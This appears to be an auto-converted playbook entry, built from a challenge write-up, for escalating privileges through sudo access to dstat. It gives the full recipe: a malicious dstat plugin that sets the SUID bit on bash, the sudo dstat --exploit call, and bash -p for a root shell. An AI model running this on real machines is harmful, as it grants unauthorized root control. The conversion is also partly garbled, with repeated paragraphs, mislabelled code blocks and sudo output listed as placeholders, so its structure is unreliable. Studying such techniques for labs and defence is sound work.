---
id: challenge-sudo-dstat-privilege-escalation-02fc25
name: sudo dstat privilege escalation
description: dstat is a versatile tool for generating system resource statistics. It allows users to create a custom plugin and execute by adding option e.g. dstat --myplugin.
category: pwn
triggers: [sudo dstat privilege escalation, general, unknown, sudo, dstat, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-54cd96e89bac
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo dstat privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-54cd96e89bac.json` (`TECH-7A3DF511A9F87106`)
**Source validation:** `imported`

## When to use

- sudo dstat privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute "dstat" command as root, we can gain access to privileges by using our malicious plugin.

```bash
sudo -l

(ALL) NOPASSWD: /usr/bin/dstat
```

### 2. 1. Create a New Dstat Plugin

First off, find locate the "dstat" directory. Assume the location of dstat is “/usr/local/share/dstat”. Create a plugin called "dstat_exploit.py" under "/usr/local/share/dstat/". dstat recognizes plugins under "/usr/local/share/dstat/". Check if the above exploit plugin has been added by executing the following command.

```bash
find / -type d -name dstat 2>/dev/null
```

### 3. 1. Create a New Dstat Plugin (command 2)

First off, find locate the "dstat" directory. Assume the location of dstat is “/usr/local/share/dstat”. Create a plugin called "dstat_exploit.py" under "/usr/local/share/dstat/". dstat recognizes plugins under "/usr/local/share/dstat/". Check if the above exploit plugin has been added by executing the following command.

```bash
import os

os.system('chmod +s /usr/bin/bash')
```

### 4. 1. Create a New Dstat Plugin (command 3)

First off, find locate the "dstat" directory. Assume the location of dstat is “/usr/local/share/dstat”. Create a plugin called "dstat_exploit.py" under "/usr/local/share/dstat/". dstat recognizes plugins under "/usr/local/share/dstat/". Check if the above exploit plugin has been added by executing the following command.

```bash
dstat --list | grep exploit
```

### 5. 2. Execute Dstat with the Malicious Plugin

Now execute "dstat" with “—exploit” flag (the flag name is determined by the suffix of the file name e.g. "dstat_\.py"). The exploit plugin executed so we enter bash as root.

```bash
sudo /usr/bin/dstat --exploit
```

### 6. 2. Execute Dstat with the Malicious Plugin (command 2)

Now execute "dstat" with “—exploit” flag (the flag name is determined by the suffix of the file name e.g. "dstat_\.py"). The exploit plugin executed so we enter bash as root.

```bash
bash -p
```

## Placeholders to review

`ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
